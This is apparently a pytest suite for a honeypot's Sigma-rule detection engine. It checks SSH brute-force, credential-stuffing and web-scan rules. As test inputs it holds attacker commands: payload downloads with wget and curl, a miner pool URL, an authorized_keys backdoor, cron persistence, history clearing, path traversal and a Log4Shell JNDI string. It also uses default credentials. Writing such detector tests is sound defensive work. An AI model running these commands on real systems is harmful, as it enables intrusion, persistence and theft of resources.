"""The Sigma engine and the rules, without Docker."""

import pytest

from detect.sigma import Rule, Unsupported, compile_condition, evaluate, load_rules

RULES = load_rules("rules/sigma")
BY_NAME = {r.name: r for r in RULES}


def ev(t, **fields):
    base = {"ts": f"2026-12-15T03:00:{t:06.3f}Z", "sensor": "test", "src_ip": "198.51.100.7", "proto": "ssh", "event": "command"}
    base.update(fields)
    return base


def fired(events):
    return sorted({a["rule"] for a in evaluate(RULES, events)})


def test_every_rule_file_loads_and_alerting_rules_carry_an_attack_technique():
    assert len(RULES) == 18
    for rule in RULES:
        if rule.generates:
            assert rule.techniques, rule.name
    assert not BY_NAME["hp_ssh_failed_login"].generates  # used by a correlation: silent on its own
    assert not BY_NAME["hp_http_probe_path"].generates


@pytest.mark.parametrize("command, rule", [
    ("uname -a", "hp_discovery_commands"),
    ("cat /proc/cpuinfo | grep name | wc -l", "hp_discovery_commands"),
    ("/bin/busybox HCHILE", "hp_busybox_probe"),
    ("cd /tmp; wget http://203.0.113.1/x", "hp_ingress_tool_transfer"),
    ("curl -O http://203.0.113.1/x", "hp_ingress_tool_transfer"),
    ("CHMOD +X /tmp/x", "hp_chmod_executable"),
    ("./x -o stratum+tcp://pool.example.net:3333", "hp_cryptominer"),
    ('echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys', "hp_ssh_authorized_keys"),
    ("(crontab -l; echo '* * * * * /tmp/x') | crontab -", "hp_cron_persistence"),
    ("unset HISTFILE", "hp_history_cleared"),
    ("cd /tmp && sh bins.sh", "hp_shell_script_run"),
])
def test_command_rules(command, rule):
    assert fired([ev(1, command=command)]) == [rule]


@pytest.mark.parametrize("command", ["ls", "cat ~/.ssh/authorized_keys", "sh", "echo hello", "wgetx", "bash -c id"])
def test_harmless_commands_fire_nothing(command):
    assert fired([ev(1, command=command)]) == []


def test_default_account_needs_a_successful_login():
    assert fired([ev(1, event="login_success", username="pi", password="raspberry")]) == ["hp_default_account_login"]
    assert fired([ev(1, event="login_failed", username="pi", password="raspberry")]) == []
    assert fired([ev(1, event="login_success", username="maria", password="x")]) == []


def test_bruteforce_needs_ten_refusals_inside_one_minute():
    nine = [ev(i, event="login_failed", username="root", password=str(i)) for i in range(9)]
    assert fired(nine) == []
    assert fired(nine + [ev(9.5, event="login_failed", username="root", password="x")]) == ["hp_ssh_bruteforce"]


def test_bruteforce_window_slides_and_groups_by_address():
    spread = [{**ev(0, event="login_failed", username="root"), "ts": f"2026-12-15T03:{m:02d}:00.000Z"} for m in range(12)]
    assert fired(spread) == []  # one a minute is never 10 within 60 s
    other = [ev(i, event="login_failed", username="root", src_ip=f"198.51.100.{i}") for i in range(12)]
    assert fired(other) == []  # 12 addresses, one try each


def test_one_alert_per_burst():
    thirty = [ev(i, event="login_failed", username="root", password=str(i)) for i in range(30)]
    assert [a["rule"] for a in evaluate(RULES, thirty)] == ["hp_ssh_bruteforce"] * 3


def test_stuffing_counts_distinct_usernames():
    same_user = [ev(i, event="login_failed", username="root", password=str(i)) for i in range(8)]
    assert fired(same_user) == []
    many = [ev(i, event="login_failed", username=f"u{i}", password="x") for i in range(8)]
    assert fired(many) == ["hp_credential_stuffing"]


def test_web_rules():
    http = dict(proto="http", event="http_request", method="GET", status=404, user_agent="x")
    assert fired([ev(1, path="/.git/config", **http)]) == ["hp_secrets_file_probe"]
    assert fired([ev(1, path="/cgi-bin/.%2E/.%2E/etc/passwd", **http)]) == ["hp_path_traversal"]
    assert fired([ev(1, path="/", **{**http, "user_agent": "${jndi:ldap://203.0.113.9/a}"})]) == ["hp_log4shell_string"]
    scan = [ev(i, path=p, **http) for i, p in enumerate(["/wp-login.php", "/phpmyadmin/", "/HNAP1/", "/boaform/x", "/actuator/health"])]
    assert fired(scan) == ["hp_web_vuln_scan"]
    assert fired([ev(1, path=p, **http) for p in ["/", "/favicon.ico", "/robots.txt"]]) == []


def test_service_in_logsource_is_respected():
    # a refused Telnet login is not an SSH login
    tries = [ev(i, proto="telnet", event="login_failed", username="root", password=str(i)) for i in range(12)]
    assert fired(tries) == []


def test_condition_grammar():
    f = compile_condition("a and not (b or c)", ["a", "b", "c"])
    assert f({"a": True, "b": False, "c": False}) and not f({"a": True, "b": True, "c": False})
    g = compile_condition("1 of sel_* and all of keep*", ["sel_1", "sel_2", "keep_x"])
    assert g({"sel_1": False, "sel_2": True, "keep_x": True})
    assert compile_condition("all of them", ["x", "y"])({"x": True, "y": True})


@pytest.mark.parametrize("doc", [
    {"title": "t", "logsource": {"product": "windows"}, "detection": {"s": {"a": 1}, "condition": "s"}},
    {"title": "t", "logsource": {"product": "honeypot-chile"}, "detection": {"s": {"a|base64": 1}, "condition": "s"}},
    {"title": "t", "logsource": {"product": "honeypot-chile"}, "detection": {"s": {"a": 1}, "condition": "s | count() > 5"}},
    {"title": "t", "correlation": {"type": "temporal", "rules": ["x"], "timespan": "1m", "condition": {"gte": 1}}},
])
def test_unsupported_parts_are_refused_not_guessed(doc):
    with pytest.raises(Unsupported):
        rule = Rule(doc)
        rule.matches({"a": "1"})
